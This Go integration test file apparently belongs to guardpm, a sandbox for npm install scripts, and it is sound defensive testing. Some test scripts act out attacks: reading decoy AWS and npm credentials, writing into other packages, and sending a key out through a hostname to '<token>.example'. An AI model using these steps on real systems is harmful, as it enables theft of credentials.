//go:build integration

package integration

import (
	"crypto/rand"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/yashraghav25/guardpm/internal/decoy"
	"github.com/yashraghav25/guardpm/internal/proxy"
	"github.com/yashraghav25/guardpm/internal/runlog"
	"github.com/yashraghav25/guardpm/internal/runplan"
	"github.com/yashraghav25/guardpm/internal/sandbox"
	"github.com/yashraghav25/guardpm/test/harness"
)

// Milestone M13: the shim, called exactly as npm calls it (`guardpm-shim -c
// <script>` in the package's folder, with npm's variables), against a real
// fetched project and a run plan like the one `guardpm ci` writes.

type shimEnv struct {
	innerEnv
	shim, plan string
	pkg        runplan.Package
	proxy      *proxy.Proxy
	alarms     *atomic.Int32 // the proxy's canary alarms (M23)
}

// log is what the shim recorded.
func (e shimEnv) log() []runlog.Entry {
	e.t.Helper()
	plan, err := runplan.Read(e.plan)
	if err != nil {
		e.t.Fatal(err)
	}
	entries, err := runlog.Read(plan.RunLog)
	if err != nil {
		e.t.Fatal(err)
	}
	return entries
}

const outsider = "writes-outside-own-dir"

func newShimEnv(t *testing.T) shimEnv {
	t.Helper()
	e := newInnerEnv(t, outsider)
	pkg := runplan.Package{
		Path: "node_modules/" + outsider, Name: outsider, Version: "1.0.0",
		Integrity: lockIntegrity(t, e.proj, outsider), Status: "new",
	}
	runDir := t.TempDir()
	// Its decoy home and tokens (M21), as guardpm ci plants them.
	home, err := decoy.Plant(filepath.Join(runDir, "home-0"), true, rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	pkg.Home, pkg.DecoyEnv = home.Dir, home.Env
	// Its proxy socket (M19), with no hosts allowed, on a short path,
	// scanning for its canaries (M23).
	netDir, err := os.MkdirTemp("", "gsn")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { os.RemoveAll(netDir) })
	p := proxy.New()
	alarms := &atomic.Int32{}
	if err := p.Scan(home.Canaries, func() { alarms.Add(1) }); err != nil {
		t.Fatal(err)
	}
	pkg.Socket = filepath.Join(netDir, "0.sock")
	if err := p.Listen(pkg.Path, pkg.Socket, nil); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { p.Close() })
	runLog, err := runlog.Create(runDir)
	if err != nil {
		t.Fatal(err)
	}
	plan, err := runplan.Write(runDir, &runplan.Plan{
		ProjectDir: e.proj, NodeDir: e.nodeDir, RunLog: runLog, Hardening: e.hardening,
		ScriptTimeoutSeconds: 60, Packages: []runplan.Package{pkg},
	})
	if err != nil {
		t.Fatal(err)
	}
	// npm finds the shim by path; guardpm acts as the shim under this name.
	shim := filepath.Join(t.TempDir(), sandbox.ShimName)
	if err := os.Symlink(guardpmBin, shim); err != nil {
		t.Fatal(err)
	}
	return shimEnv{innerEnv: e, shim: shim, plan: plan, pkg: pkg, proxy: p, alarms: alarms}
}

// call runs script through the shim in the package's folder, with the
// identity npm would claim for it.
func (e shimEnv) call(name, version, integrity, script string, extra ...string) harness.Result {
	e.t.Helper()
	env := []string{
		"PATH=" + e.nodeDir + ":/usr/bin:/bin",
		sandbox.PlanEnv + "=" + e.plan,
		"npm_lifecycle_event=postinstall",
		"npm_package_name=" + name,
		"npm_package_version=" + version,
		"npm_package_integrity=" + integrity,
	}
	return harness.Exec(e.t, filepath.Join(e.proj, e.pkg.Path), append(env, extra...), e.shim, "-c", script)
}

func (e shimEnv) marker() (harness.Marker, bool) {
	m, ok := harness.ReadMarkers(e.t, e.proj)[harness.MarkerKey(outsider, "1.0.0", "postinstall")]
	return m, ok
}

const outsiderScript = "node probe.js postinstall writeSibling no-script writeProjectRoot"

func TestShimRefusesAForgedIdentity(t *testing.T) {
	e := newShimEnv(t)
	for _, c := range []struct{ name, version, integrity, want string }{
		{"no-script", "1.0.0", e.pkg.Integrity, `npm_package_name="no-script"`},
		{outsider, "9.9.9", e.pkg.Integrity, `npm_package_version="9.9.9"`},
		{outsider, "1.0.0", "sha512-Zm9yZ2Vk", `npm_package_integrity="sha512-Zm9yZ2Vk"`},
		{outsider, "1.0.0", "", "npm_package_integrity"},
	} {
		r := e.call(c.name, c.version, c.integrity, outsiderScript)
		if r.Code != 2 || !strings.Contains(r.Stderr, "refusing to run") || !strings.Contains(r.Stderr, c.want) {
			t.Errorf("%s@%s %q: exit %d, stderr %q; want a refusal naming %s", c.name, c.version, c.integrity, r.Code, r.Stderr, c.want)
		}
		if _, ok := e.marker(); ok {
			t.Fatalf("%s@%s %q: the script ran despite the forged identity", c.name, c.version, c.integrity)
		}
	}
	// Every refusal is on record, with its reason (M14).
	log := e.log()
	if len(log) != 4 {
		t.Fatalf("run log has %d entries, want 4: %+v", len(log), log)
	}
	for _, entry := range log {
		if entry.Action != runlog.Refused || entry.Path != e.pkg.Path || entry.Reason == "" {
			t.Errorf("entry = %+v", entry)
		}
	}
}

func TestShimRunsTheRealIdentityInItsOwnSandbox(t *testing.T) {
	e := newShimEnv(t)
	r := e.call(outsider, "1.0.0", e.pkg.Integrity, outsiderScript)
	if r.Code != 0 {
		t.Fatalf("exit %d\nstdout: %s\nstderr: %s", r.Code, r.Stdout, r.Stderr)
	}
	m, ok := e.marker()
	if !ok {
		t.Fatal("the script didn't run")
	}
	// The shim recorded the run, with the script's own result (M14).
	if log := e.log(); len(log) != 1 || log[0].Action != runlog.Ran || log[0].Path != e.pkg.Path ||
		log[0].Event != "postinstall" || log[0].ExitCode != 0 || log[0].DurationMs <= 0 {
		t.Errorf("run log = %+v", log)
	}
	if a, ok := m.Find("writeSibling"); !ok || a.OK {
		t.Errorf("writeSibling = %+v, want it to fail", a)
	}
	if _, err := os.Stat(filepath.Join(e.proj, "node_modules/no-script/pwned.txt")); !os.IsNotExist(err) {
		t.Error("the script wrote into another package on the host")
	}
	if _, err := os.Stat(filepath.Join(e.proj, "pwned-by-"+outsider+".txt")); !os.IsNotExist(err) {
		t.Error("the script wrote into the project root on the host")
	}
}

// A package's own folder is writable, but the packages nested in its
// node_modules are other packages (spec D7).
func TestShimKeepsNestedPackagesReadOnly(t *testing.T) {
	e := newShimEnv(t)
	own := filepath.Join(e.proj, e.pkg.Path)
	nested := filepath.Join(own, "node_modules", "no-script")
	if err := os.MkdirAll(nested, 0o755); err != nil {
		t.Fatal(err)
	}
	r := e.call(outsider, "1.0.0", e.pkg.Integrity,
		"echo own > own.txt && if (echo x > node_modules/no-script/pwned.txt) 2>/dev/null; then echo NESTED-WRITABLE; fi")
	if r.Code != 0 {
		t.Fatalf("exit %d\nstdout: %s\nstderr: %s", r.Code, r.Stdout, r.Stderr)
	}
	if _, err := os.Stat(filepath.Join(own, "own.txt")); err != nil {
		t.Errorf("the package couldn't write its own folder: %v", err)
	}
	if strings.Contains(r.Stdout, "NESTED-WRITABLE") {
		t.Error("a write into the nested package succeeded inside the sandbox")
	}
	if _, err := os.Stat(filepath.Join(nested, "pwned.txt")); !os.IsNotExist(err) {
		t.Error("the script wrote into a nested package on the host")
	}
}

// Spec D17, M15: an optional package's own failure is softened (removed
// later, the install goes on); a stop by guardpm itself never is.
func TestShimOptionalFailures(t *testing.T) {
	e := newShimEnv(t)
	p, err := runplan.Read(e.plan)
	if err != nil {
		t.Fatal(err)
	}
	p.Packages[0].Optional, p.ScriptTimeoutSeconds = true, 1
	if _, err := runplan.Write(filepath.Dir(e.plan), p); err != nil {
		t.Fatal(err)
	}

	// Its time limit: the install fails, as for any package.
	start := time.Now()
	r := e.call(outsider, "1.0.0", e.pkg.Integrity, "node -e 'setTimeout(() => {}, 30000)'")
	if r.Code != 124 || time.Since(start) > 15*time.Second {
		t.Errorf("timed out: exit %d after %s, want 124 at the limit\nstderr: %s", r.Code, time.Since(start), r.Stderr)
	}
	// A failure of its own: the shim tells npm it's fine and records it.
	r = e.call(outsider, "1.0.0", e.pkg.Integrity, "exit 3")
	if r.Code != 0 || !strings.Contains(r.Stderr, "failed with exit code 3; it's an optional dependency") {
		t.Errorf("own failure: exit %d, stderr %q", r.Code, r.Stderr)
	}
	// Its next script doesn't run.
	r = e.call(outsider, "1.0.0", e.pkg.Integrity, "echo > ran-anyway")
	if r.Code != 0 {
		t.Errorf("after the failure: exit %d, stderr %q", r.Code, r.Stderr)
	}
	if _, err := os.Stat(filepath.Join(e.proj, e.pkg.Path, "ran-anyway")); !os.IsNotExist(err) {
		t.Error("a script ran after the optional package had failed")
	}

	log := e.log()
	if len(log) != 3 {
		t.Fatalf("run log = %+v", log)
	}
	if log[0].Action != runlog.Ran || !log[0].TimedOut || log[0].ExitCode != 124 {
		t.Errorf("the timeout was recorded as %+v", log[0])
	}
	if log[1].Action != runlog.OptionalFailed || log[1].ExitCode != 3 {
		t.Errorf("the failure was recorded as %+v", log[1])
	}
	if log[2].Action != runlog.OptionalFailed || log[2].Reason == "" {
		t.Errorf("the skipped script was recorded as %+v", log[2])
	}
}

// M19 review focus, inside the sandbox: a script sees its own proxy socket
// and nothing else of where the sockets live.
func TestShimSandboxSeesOnlyItsOwnSocket(t *testing.T) {
	e := newShimEnv(t)
	netDir := filepath.Dir(e.pkg.Socket)
	r := e.call(outsider, "1.0.0", e.pkg.Integrity,
		"ls -A /run/guardpm; if ls "+netDir+" >/dev/null 2>&1; then echo SOCKET-DIR-VISIBLE; fi; echo HTTP_PROXY=$HTTP_PROXY")
	if r.Code != 0 {
		t.Fatalf("exit %d\n%s\n%s", r.Code, r.Stdout, r.Stderr)
	}
	lines := strings.Fields(r.Stdout)
	if len(lines) < 2 || lines[0] != "proxy.sock" || strings.Contains(r.Stdout, "SOCKET-DIR-VISIBLE") {
		t.Errorf("the sandbox sees: %q", r.Stdout)
	}
	if !strings.Contains(r.Stdout, "HTTP_PROXY=http://"+sandbox.ProxyListen) {
		t.Errorf("no proxy variable: %q", r.Stdout)
	}
}

// M21: a script finds its package's decoys at the usual places, in its
// files and its environment, and never what the shim itself was started
// with (npm passes the outer sandbox's environment along).
func TestScriptSeesItsDecoys(t *testing.T) {
	e := newShimEnv(t)
	realKey := canary(t, "aws")
	r := e.call(outsider, "1.0.0", e.pkg.Integrity, `
cat "$HOME/.aws/credentials"
echo "env-key=$AWS_SECRET_ACCESS_KEY"
echo "npm-token=$NPM_TOKEN"
grep -c _authToken "$HOME/.npmrc"
ls -A "$HOME"
if (echo x > "$HOME/.aws/credentials") 2>/dev/null; then echo DECOY-WRITABLE; fi
`, "AWS_SECRET_ACCESS_KEY="+realKey, "NPM_TOKEN=npm_from_the_outer_sandbox")
	if r.Code != 0 {
		t.Fatalf("exit %d\n%s\n%s", r.Code, r.Stdout, r.Stderr)
	}
	out := r.Stdout
	for _, want := range []string{
		"[default]\naws_access_key_id = AKIA",
		"env-key=" + e.pkg.DecoyEnv["AWS_SECRET_ACCESS_KEY"],
		"npm-token=" + e.pkg.DecoyEnv["NPM_TOKEN"],
		".aws", ".ssh", ".config", ".docker", ".git-credentials", ".npmrc",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("output doesn't contain %q:\n%s", want, out)
		}
	}
	if strings.Contains(out, realKey) || strings.Contains(out, "npm_from_the_outer_sandbox") {
		t.Errorf("a real value reached the script:\n%s", out)
	}
	if strings.Contains(out, "DECOY-WRITABLE") {
		t.Error("the script could change its decoys")
	}
}

// M23, from inside a real inner sandbox: a decoy token hidden in a hostname
// (DNS-style exfiltration, `<token>.example`). Node lowercases the name and
// sends it through the sandbox's forwarder; the proxy finds the token
// anyway, refuses the request before any DNS, and raises the alarm.
func TestCanaryInAHostnameFromASandbox(t *testing.T) {
	e := newShimEnv(t)
	r := e.call(outsider, "1.0.0", e.pkg.Integrity, `node -e '
require("http").get("http://" + process.env.AWS_ACCESS_KEY_ID + ".example/", (r) => console.log("status " + r.statusCode))
  .on("error", (err) => console.log("error " + err.code));
'`)
	if r.Code != 0 || !strings.Contains(r.Stdout, "status 403") {
		t.Fatalf("exit %d, want the proxy's 403\n%s\n%s", r.Code, r.Stdout, r.Stderr)
	}
	token := strings.ToLower(e.pkg.DecoyEnv["AWS_ACCESS_KEY_ID"])
	found := false
	for _, ev := range e.proxy.Events() {
		if ev.Canary == "hostname" && strings.Contains(ev.Host, token) && ev.Socket == e.pkg.Path {
			found = true
		}
	}
	if !found || e.alarms.Load() == 0 {
		t.Errorf("no hostname canary event (alarms %d): %+v", e.alarms.Load(), e.proxy.Events())
	}
}
